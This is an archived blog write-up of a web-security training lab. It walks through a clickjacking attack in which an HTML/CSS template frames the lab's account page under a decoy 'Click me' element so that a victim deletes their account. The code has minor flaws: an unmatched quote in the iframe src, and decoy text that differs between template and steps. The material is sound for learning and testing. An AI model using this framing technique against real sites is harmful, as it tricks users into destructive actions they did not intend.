# 16.1 Lab

- **Source URL:** https://cyberw1ng.medium.com/16-1-lab-basic-clickjacking-with-csrf-token-protection-2023-7ebe264163cc?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20240731002059/https://cyberw1ng.medium.com/16-1-lab-basic-clickjacking-with-csrf-token-protection-2023-7ebe264163cc
- **Fetched:** 2026-12-14
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/4243 (id 4243)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# 16.1 Lab: Basic clickjacking with CSRF token protection | 2023

## This lab contains login functionality and a delete account button that is protected by a CSRF token. A user will click on elements that display the word “click” on a decoy website. To Solve the lab Craft some HTML that frames the account page and fools the user into deleting their account | Karthikeyan Nagaraj

# Description

This lab contains login functionality and a delete account button that is protected by a [CSRF](https://portswigger.net/web-security/csrf) token. A user will click on elements that display the word “click” on a decoy website.

To solve the lab, craft some HTML that frames the account page and fools the user into deleting their account. The lab is solved when the account is deleted.

You can log in to your own account using the following credentials: `wiener:peter`

# Solution

1. Log in to your account on the target website.
2. Go to the exploit server and paste the following HTML template into the **Body** section:

3\. Make the following adjustments to the template:

```
<style>
   iframe {
       position:relative;
       width:750px;
       height: 600px;
       opacity: 1;
       z-index: 2;
    }
 
    div {
       position:absolute;
       top:500px;
       left:60px;
       z-index: 1;
    }
</style>
<div>Click me</div>
<iframe src=https://YOUR_LAB-ID.web-security-academy.net/my-account"></iframe>
```
4\. Click **Store** and then **View Exploit**.

5\. Hover over **Test me** and ensure the cursor changes to a hand indicating that the div element is positioned correctly. **Do not actually click the “Delete account” button yourself.** If you do, the lab will be broken and you will need to wait until it resets to try again (about 20 minutes). If the div does not line up properly, adjust the `top` and `left` properties of the style sheet.

6\. Click on **Deliver exploit to victim** and the lab should be solved.

If you would like to support me so that I can create more free content — [https://www.buymeacoffee.com/cyberw1ng](https://www.buymeacoffee.com/cyberw1ng)

Thank you for Reading!

Happy Hacking \~

`Author: Karthikeyan Nagaraj ~ Cyberw1ng`
Telegram Channel for Ethical Hacking Dumps — [https://t.me/ethicalhackingessentials](https://t.me/ethicalhackingessentials)
